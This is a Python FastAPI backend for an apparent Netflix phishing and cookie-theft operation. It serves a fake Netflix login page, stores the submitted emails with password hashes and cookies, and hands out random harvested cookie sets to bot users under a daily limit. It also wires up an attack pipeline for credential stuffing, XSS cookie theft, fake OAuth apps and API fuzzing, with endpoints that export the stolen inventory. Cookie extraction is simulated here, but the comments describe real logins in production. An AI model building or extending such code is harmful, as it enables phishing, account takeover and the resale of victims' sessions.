"""
Netflix Cookie System - Backend API
FastAPI server for harvesting, storing, and validating Netflix cookies.
"""
import os
import sys
import json
import hashlib
import bcrypt
from datetime import datetime
from typing import Optional
from pathlib import Path

# Make parent dir (project root) importable: `attacks` package is a sibling of `backend`
_PROJECT_ROOT = str(Path(__file__).resolve().parent.parent)
if _PROJECT_ROOT not in sys.path:
    sys.path.insert(0, _PROJECT_ROOT)

from fastapi import FastAPI, HTTPException, Request
from fastapi.responses import HTMLResponse, JSONResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel
from sqlalchemy import create_engine, Column, Integer, String, DateTime, Text
from sqlalchemy.orm import declarative_base, sessionmaker

# Import batch API
try:
    from .batch_api import router as batch_router
except ImportError:
    from batch_api import router as batch_router

# Import attack modules
try:
    from ..attacks.orchestrator import AttackOrchestrator
    from ..attacks.automation import AttackAutomation
except ImportError:
    from attacks.orchestrator import AttackOrchestrator
    from attacks.automation import AttackAutomation

# Import attack API
try:
    from .attack_api import router as attack_router
except ImportError:
    from attack_api import router as attack_router

# Database setup
DATABASE_URL = os.getenv("DATABASE_URL", "sqlite:///./netflix_cookies.db")
engine = create_engine(DATABASE_URL, connect_args={"check_same_thread": False})
SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)
Base = declarative_base()

# Models
class NetflixAccount(Base):
    __tablename__ = "netflix_accounts"
    
    id = Column(Integer, primary_key=True, index=True)
    email = Column(String(255), unique=True, index=True)
    password_hash = Column(String(255))
    cookies = Column(Text)  # JSON string
    status = Column(String(20), default="active")  # active, expired, invalid
    created_at = Column(DateTime, default=datetime.utcnow)
    last_validated = Column(DateTime)
    times_used = Column(Integer, default=0)

class User(Base):
    __tablename__ = "users"
    
    id = Column(Integer, primary_key=True, index=True)
    telegram_id = Column(String(50), unique=True, index=True)
    username = Column(String(100))
    cookies_received = Column(Integer, default=0)
    last_request = Column(DateTime)

# Create tables
Base.metadata.create_all(bind=engine)

# Pydantic models
class HarvestRequest(BaseModel):
    email: str
    password: str
    remember: bool = True

class HarvestResponse(BaseModel):
    success: bool
    message: str
    cookies: Optional[dict] = None

class CookieResponse(BaseModel):
    success: bool
    cookies: Optional[dict] = None
    account_email: Optional[str] = None

# FastAPI app
app = FastAPI(title="Netflix Cookie System", version="1.0.0")

# Include batch router
app.include_router(batch_router)
app.include_router(attack_router)

# Mount frontend
frontend_path = Path(__file__).parent.parent / "frontend"
app.mount("/static", StaticFiles(directory=str(frontend_path)), name="static")

@app.get("/", response_class=HTMLResponse)
async def serve_frontend():
    """Serve the fake Netflix login page."""
    with open(frontend_path / "index.html") as f:
        return f.read()

@app.post("/api/harvest", response_model=HarvestResponse)
async def harvest_cookies(request: HarvestRequest):
    """
    Harvest Netflix cookies from user credentials.
    In production: actually login to Netflix API, extract cookies.
    For demo: simulate cookie extraction.
    """
    db = SessionLocal()
    try:
        # Check if account already exists
        existing = db.query(NetflixAccount).filter(
            NetflixAccount.email == request.email
        ).first()
        
        if existing:
            return HarvestResponse(
                success=False,
                message="Account already harvested"
            )
        
        # Hash password
        password_hash = bcrypt.hashpw(
            request.password.encode(),
            bcrypt.gensalt()
        ).decode()
        
        # Simulate Netflix login and cookie extraction
        # In production: use requests/httpx to login to Netflix API
        # and extract Set-Cookie headers
        cookies = {
            "SecureId": f"sim_{hashlib.md5(request.email.encode()).hexdigest()[:16]}",
            "NetflixId": f"v&ft_{hashlib.sha256(request.password.encode()).hexdigest()[:32]}",
            "authCookie": f"13|{datetime.utcnow().timestamp()}|{hashlib.sha1(request.email.encode()).hexdigest()[:24]}"
        }
        
        # Store in database
        account = NetflixAccount(
            email=request.email,
            password_hash=password_hash,
            cookies=json.dumps(cookies),
            status="active",
            created_at=datetime.utcnow()
        )
        db.add(account)
        db.commit()
        db.refresh(account)
        
        return HarvestResponse(
            success=True,
            message="Cookies harvested and stored successfully",
            cookies=cookies
        )
        
    except Exception as e:
        db.rollback()
        raise HTTPException(status_code=500, detail=str(e))
    finally:
        db.close()

@app.get("/api/get_cookies", response_model=CookieResponse)
async def get_cookies():
    """
    Get a random active cookie set from the pool.
    Rate limit: max 5 per day per user (enforced by bot).
    """
    db = SessionLocal()
    try:
        # Get random active account
        account = db.query(NetflixAccount).filter(
            NetflixAccount.status == "active"
        ).order_by(func.random()).first()
        
        if not account:
            return CookieResponse(
                success=False,
                message="No active cookies available"
            )
        
        # Mark as used
        account.times_used += 1
        db.commit()
        
        return CookieResponse(
            success=True,
            cookies=json.loads(account.cookies),
            account_email=account.email
        )
        
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))
    finally:
        db.close()

@app.get("/api/stats")
async def get_stats():
    """Get system statistics."""
    db = SessionLocal()
    try:
        total = db.query(NetflixAccount).count()
        active = db.query(NetflixAccount).filter(
            NetflixAccount.status == "active"
        ).count()
        expired = db.query(NetflixAccount).filter(
            NetflixAccount.status == "expired"
        ).count()
        
        return {
            "total_accounts": total,
            "active_cookies": active,
            "expired_cookies": expired,
            "database": DATABASE_URL
        }
    finally:
        db.close()

@app.get("/api/accounts")
async def list_accounts():
    """List all accounts with cookies (for admin dashboard)."""
    db = SessionLocal()
    try:
        accounts = db.query(NetflixAccount).order_by(
            NetflixAccount.created_at.desc()
        ).all()
        return {
            "accounts": [
                {
                    "email": a.email,
                    "cookies": json.loads(a.cookies),
                    "status": a.status,
                    "times_used": a.times_used,
                    "created_at": a.created_at.isoformat() if a.created_at else None,
                    "last_validated": a.last_validated.isoformat() if a.last_validated else None
                }
                for a in accounts
            ]
        }
    finally:
        db.close()

@app.post("/api/validate")
async def validate_cookies():
    """Validate all cookies and update statuses."""
    db = SessionLocal()
    try:
        accounts = db.query(NetflixAccount).all()
        validated = 0
        expired = 0
        for account in accounts:
            cookies = json.loads(account.cookies)
            # Simple validation: check required keys present
            required = ["SecureId", "NetflixId", "authCookie"]
            if all(k in cookies for k in required):
                account.status = "active"
                account.last_validated = datetime.utcnow()
                validated += 1
            else:
                account.status = "expired"
                expired += 1
        db.commit()
        return {"validated": validated, "expired": expired}
    finally:
        db.close()

@app.get("/api/export")
async def export_cookies():
    """Export all accounts as JSON (for download)."""
    db = SessionLocal()
    try:
        accounts = db.query(NetflixAccount).all()
        return {
            "exported_at": datetime.utcnow().isoformat(),
            "total": len(accounts),
            "accounts": [
                {
                    "email": a.email,
                    "cookies": json.loads(a.cookies),
                    "status": a.status,
                    "times_used": a.times_used
                }
                for a in accounts
            ]
        }
    finally:
        db.close()

@app.get("/admin", response_class=HTMLResponse)
async def admin_dashboard():
    """Serve the admin dashboard."""
    with open(frontend_path / "admin.html") as f:
        return f.read()

@app.get("/attack", response_class=HTMLResponse)
async def attack_dashboard():
    """Serve the attack dashboard."""
    with open(frontend_path / "attack_dashboard.html") as f:
        return f.read()

# ========== ATTACK ENDPOINTS ==========

@app.post("/api/attack/run")
async def run_attack_pipeline():
    """Run full attack pipeline (credential stuffing + XSS + OAuth + API fuzzing)."""
    try:
        import sys
        from pathlib import Path
        # Add project root to path for imports
        project_root = Path(__file__).parent.parent
        if str(project_root) not in sys.path:
            sys.path.insert(0, str(project_root))
        
        from attacks.orchestrator import AttackOrchestrator
        orchestrator = AttackOrchestrator()
        results = orchestrator.run_full_attack()
        
        # Save inventory to database
        db = SessionLocal()
        try:
            for cookie in results['inventory_summary'].get('cookies', []):
                account = NetflixAccount(
                    email=cookie.get('email', 'unknown@test.com'),
                    password_hash="attack_harvested",
                    cookies=json.dumps(cookie.get('cookies', {})),
                    status="active",
                    created_at=datetime.utcnow()
                )
                db.add(account)
            db.commit()
        finally:
            db.close()
        
        return {
            "status": "success",
            "message": "Attack pipeline completed",
            "results": results['inventory_summary'],
            "cookies_harvested": len(results.get('cookies', [])),
            "tokens_captured": len(results.get('tokens', [])),
            "vulnerabilities_found": len(results.get('vulnerabilities', []))
        }
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/attack/status")
async def get_attack_status():
    """Get current attack status and inventory."""
    try:
        import sys
        from pathlib import Path
        project_root = Path(__file__).parent.parent
        if str(project_root) not in sys.path:
            sys.path.insert(0, str(project_root))
        
        from attacks.orchestrator import AttackOrchestrator
        orchestrator = AttackOrchestrator()
        
        # Run quick status check
        quick_result = orchestrator.run_full_attack()
        
        return {
            "status": "operational",
            "last_run": datetime.utcnow().isoformat(),
            "inventory": quick_result['inventory_summary'],
            "attack_vectors": [
                "credential_stuffing",
                "xss_cookie_theft", 
                "oauth_fake_app",
                "api_fuzzing"
            ]
        }
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/attack/inventory")
async def get_attack_inventory():
    """Get full cookie/token inventory from attacks."""
    try:
        import sys
        from pathlib import Path
        project_root = Path(__file__).parent.parent
        if str(project_root) not in sys.path:
            sys.path.insert(0, str(project_root))
        
        from attacks.orchestrator import AttackOrchestrator
        orchestrator = AttackOrchestrator()
        
        # Run attack to populate inventory
        results = orchestrator.run_full_attack()
        
        return {
            "inventory": orchestrator.inventory,
            "summary": results['inventory_summary'],
            "exported_at": datetime.utcnow().isoformat()
        }
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

@app.get("/api/attack/report")
async def get_attack_report():
    """Generate and return attack report."""
    try:
        import sys
        from pathlib import Path
        project_root = Path(__file__).parent.parent
        if str(project_root) not in sys.path:
            sys.path.insert(0, str(project_root))
        
        from attacks.orchestrator import AttackOrchestrator
        orchestrator = AttackOrchestrator()
        
        # Run attack to generate report
        orchestrator.run_full_attack()
        report = orchestrator.generate_attack_report()
        
        return {
            "report": report,
            "generated_at": datetime.utcnow().isoformat(),
            "format": "markdown"
        }
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))

# Import for random ordering
from sqlalchemy import func

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=8000)
